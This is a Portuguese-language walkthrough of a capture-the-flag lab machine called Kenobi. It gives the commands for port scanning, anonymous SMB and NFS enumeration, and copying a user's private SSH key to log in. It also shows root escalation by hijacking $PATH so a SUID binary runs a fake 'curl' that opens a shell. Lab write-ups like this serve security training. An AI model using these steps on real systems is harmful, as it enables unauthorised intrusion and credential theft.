# Introdução

Iniciamos a máquina alvo e conectei pelo openvpn.

**IP ALVO: 10.64.169.119**

Começaremos com o nmap enumerando as portas abertas como primeira task.

### Task 1: Enumerando a máquina alvo
```bash
nmap 10.64.169.119
```
=> Resultado:
| PORT | STATE | SERVICE |
| --- | --- | --- |
| 21/tcp | open | ftp |
| 22/tcp | open | ssh |
| 80/tcp | open | tcpwrapped |
| 111/tcp | open | tcpwrapped |
| 139/tcp | open | tcpwrapped |
| 143/tcp | filtered | imap |

Então descobrimos quantas portas estão abertas.

### Task 2: Enumerando Samba por compartilhamentos

Com o comando:
```bash
smbclient -L //10.64.169.119 -N
```
Conseguimos enumerar quantos compartilhamentos estão disponíveis no smb.

=> Resultado:

| Sharename | Type | Comment |
| --- | --- | --- |
| print$ | Disk | Printer Drivers |
| **anonymous** | **Disk** | |
| IPC$ | IPC | IPC Service (kenobi server (Samba, Ubuntu)) |

após entrar como anonymous, sem senha, conseguimos extrair o arquivo `log.txt`.

executando: 
```bash 
cat log.txt
```
vemos que o usuário Kenobi salvou a senha `id_rsa` no diretório `home/kenobi/.ssh/id_rsa.` (uma chave ssh).

Usando um script do nmap que a própria sala nos disponibiliza, conseguimos ver quais diretórios conseguimos montar:

```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount 10.64.169.119
```
=> Resultado:

```text
PORT    STATE SERVICE
111/tcp open rpcibnd
| nfs-showmount:
|_ /var * 
```
### Task 3: Ganhando acesso inicial com ProFTPD

Usando o comando:
```bash
nmap -p 21 -sV 10.64.169.119
```
Temos a versão do ProFTPD usado na porta 21 (FTP Padrão) e,
usando o comando:

```bash
searchsploit ProFTPD x.x.x (versão do ProFTPD)
```
Temos a quantidade de exploits.`searchsploit` é uma ferramenta de busca de vulnerabilidade direto do site exploit-db.com.

O módulo mod_copy implementa os comandos **SITE CPFR** e **SITE CPTO**, que podem ser usados para copiar arquivos/diretórios de um local para outro no servidor. Qualquer cliente não autenticado pode utilizar esses comando para copiar arquivos de qualquer parte do sistema de arquivos para um destino escolhido.

Montando o diretório /var/tmp na nossa máquina:
```bash
mkdir /mnt/kenobiNFS
mount 10.64.169.119:/var /mnt/kenobiNFS
ls -la /mnt/kenobiNFS
```
Agora temos uma montagem de rede na nossa máquina. Podemos acessar /var/tmp, obter a chave privada `id_rsa` e, em seguida, fazer login na conta do Kenobi.

```bash
cp /mnt/kenobiNFS/tmp/id_rsa .
sudo chmod 600 id_rsa
ssh -i id_rsa kenobi@10.64.169.119
```

Conectando com o usuário Kenobi pelo ssh. Achando a user flag.

### Task 4: Escalação de privilégios por meio da manipulação de variáveis de caminho

| Permissão | Nos Arquivos | Nos diretórios |
| --- | --- | --- |
| SUID Bit | O usuário executa o arquivo com as permissões do proprietário do arquivo | - |
| SGID Bit | O usuário executa o arquivo com a permissão do proprietário do grupo. | O arquivo criado no diretório recebe o mesmo proprietário de grupo. |
| Sticky Bit | - | Os usuários não podem excluir arquivos de outros usuários. |

Rodamos `find / -perm -u=s -type f 2>/dev/null` e o arquivo fora do padrão foi `/usr/bin/menu`. 
Executando o binário, mostra 3 opções, e usando strings /usr/bin/menu vemos que ele chama curl, uname -r e ifconfig sem caminho completo.

Como o binário roda com SUID (dono root), dá pra manipular a variável $PATH:
```bash
echo /bin/sh > curl
chmod 777 curl
export PATH=/tmp:$PATH
/usr/bin/menu
```

Ao escolher a opção 1, o `menu` busca `curl` no `$PATH` e acha o nosso falso primeiro, que é na verdade uma shell. Como o `menu` roda como root, a shell também vira root (uid=0).

